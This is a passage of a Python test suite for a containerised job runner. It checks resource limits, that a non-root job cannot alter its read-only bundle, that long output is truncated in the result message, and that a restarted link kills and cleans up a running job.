fi
echo limits-read
"""}
    job, _ = approve(fake_hub, project, coder, template="long", files=files, command=["./limits.sh"])
    host_pids = None
    if engine.gvisor:
        container = eventually(lambda: next((r for r in engine.containers(project.name)
                                            if r.labels.get(f"{LABEL_PREFIX}instance-id") == job
                                            and r.raw.get("State", {}).get("Running")), None), 30)
        assert container, "the running job container appeared"
        host_pids = host_pids_max(container.raw)
        assert host_pids == 64, container.raw
    assert eventually(lambda: status(coder, job)["state"] == "done", 30)
    assert status(coder, job).get("exit", 0) == 0, status(coder, job)
    [message] = result_message(fake_hub, project, job)
    text = message["Text"]
    assert "limits-read" in text, text
    limits = {}
    for line in text.splitlines():
        if line.startswith("LIMIT ") and "=" in line:
            key, value = line[6:].split("=", 1)
            limits[key] = value.strip()
    if "missing" == limits.get("/sys/fs/cgroup/memory.max", "missing"):
        memory = int(limits["/sys/fs/cgroup/memory/memory.limit_in_bytes"])
    else:
        memory = int(limits["/sys/fs/cgroup/memory.max"])
    assert memory == 256 * 1024 * 1024, limits
    if "/sys/fs/cgroup/cpu.max" in limits and "missing" not in limits["/sys/fs/cgroup/cpu.max"]:
        quota, period = map(int, limits["/sys/fs/cgroup/cpu.max"].split())
    else:
        quota, period = int(limits["/sys/fs/cgroup/cpu/cpu.cfs_quota_us"]), int(limits["/sys/fs/cgroup/cpu/cpu.cfs_period_us"])
    assert quota == 100000 and period == 100000, limits
    inside_pids = limits.get("/sys/fs/cgroup/pids.max")
    if inside_pids in (None, "missing"):
        inside_pids = limits.get("/sys/fs/cgroup/pids/pids.max")
    if inside_pids not in (None, "missing", "max"):
        pids = int(inside_pids)
    else:
        assert host_pids is not None, f"pids.max is only in the host cgroup and was not read: {limits}"
        pids = host_pids
    assert pids == 64, limits
    assert eventually(lambda: gone(engine, project, job))


def test_a_job_cannot_modify_its_bundle_or_egzo(project, coder, fake_hub):
    """The job's user is non-zero on every engine, rootless included, so the root-owned 0555 bundle and /egzo stay immutable:
    chmod, writing, unlinking or replacing them all fail."""
    files = {"run.sh": """#!/bin/sh
set -u
if [ "$(id -u)" = "0" ]; then
  echo "the job ran as root" >&2
  exit 20
fi
if (chmod +w /job/run.sh) 2>/dev/null; then echo "chmod worked" >&2; exit 21; fi
if (printf x >> /job/run.sh) 2>/dev/null; then echo "write worked" >&2; exit 22; fi
if (rm -f /job/run.sh) 2>/dev/null; then echo "unlink worked" >&2; exit 23; fi
if (touch /job/extra) 2>/dev/null; then echo "create worked" >&2; exit 24; fi
if (chmod +w /egzo) 2>/dev/null; then echo "chmod egzo worked" >&2; exit 25; fi
if (mv /egzo /egzo.new) 2>/dev/null; then echo "replace egzo worked" >&2; exit 26; fi
test -x /job/run.sh
echo bundle-immutable
"""}
    job, _ = approve(fake_hub, project, coder, files=files)
    assert eventually(lambda: status(coder, job)["state"] == "done")
    result = status(coder, job)
    assert result.get("exit", 0) == 0, result
    [message] = result_message(fake_hub, project, job)
    assert "bundle-immutable" in message["Text"], message["Text"]


def test_a_job_with_two_full_streams_still_sends_its_result_message(project, coder, fake_hub):
    """8 KB on each stream plus the headers exceeded the message limit, and clipText appended its ellipsis past the limit, so
    the result was dropped silently. The message is budgeted to fit and carries both streams, truncated."""
    files = {"run.sh": """#!/bin/sh
head -c 8192 /dev/zero | tr '\\0' o
head -c 8192 /dev/zero | tr '\\0' e >&2
exit 0
"""}
    job, _ = approve(fake_hub, project, coder, files=files)
    assert eventually(lambda: status(coder, job)["state"] == "done")
    assert status(coder, job).get("exit", 0) == 0
    [message] = result_message(fake_hub, project, job)
    text = message["Text"]
    assert "--- stdout ---" in text and "--- stderr ---" in text, text
    assert "too long" in text and "all output streamed" in text, text


def test_a_link_restart_mid_run_kills_and_cleans_the_job(project, coder, fake_hub, engine):
    """A link that dies mid-run leaves a container and network behind. The new link finds the job control still calls running,
    revokes its credential, removes both, and ends it as killed for link restarted."""
    job, _ = approve(fake_hub, project, coder, template="long",
                     files={"sleep.sh": "#!/bin/sh\nsleep 60\n"}, command=["./sleep.sh"])
    assert eventually(lambda: status(coder, job)["state"] == "running")
    project.ok("restart link", timeout=120)
    project.ok("project up", timeout=300)
    assert eventually(lambda: status(coder, job)["state"] == "killed", 30)
    assert "link restarted" in status(coder, job)["reason"], status(coder, job)
    [event] = [e for e in fake_hub.feed(project.name, "events") if e["Type"] == "job.killed" and e["ID"] == job]
    assert "link restarted" in event["Job"]["reason"] and event["Job"]["killed_by"] == "egzo", event
    [message] = result_message(fake_hub, project, job)
    assert "link restarted" in message["Text"], message["Text"]
    assert eventually(lambda: gone(engine, project, job)), "the restarted link removed the job's container and network"
    bound = json.loads(engine.exec(f"{project.name}-proxy-1", "/egzo", "proxy", "request", "GET", "/jobs").stdout)
    assert job not in bound, "the restarted link revoked the job's credential"
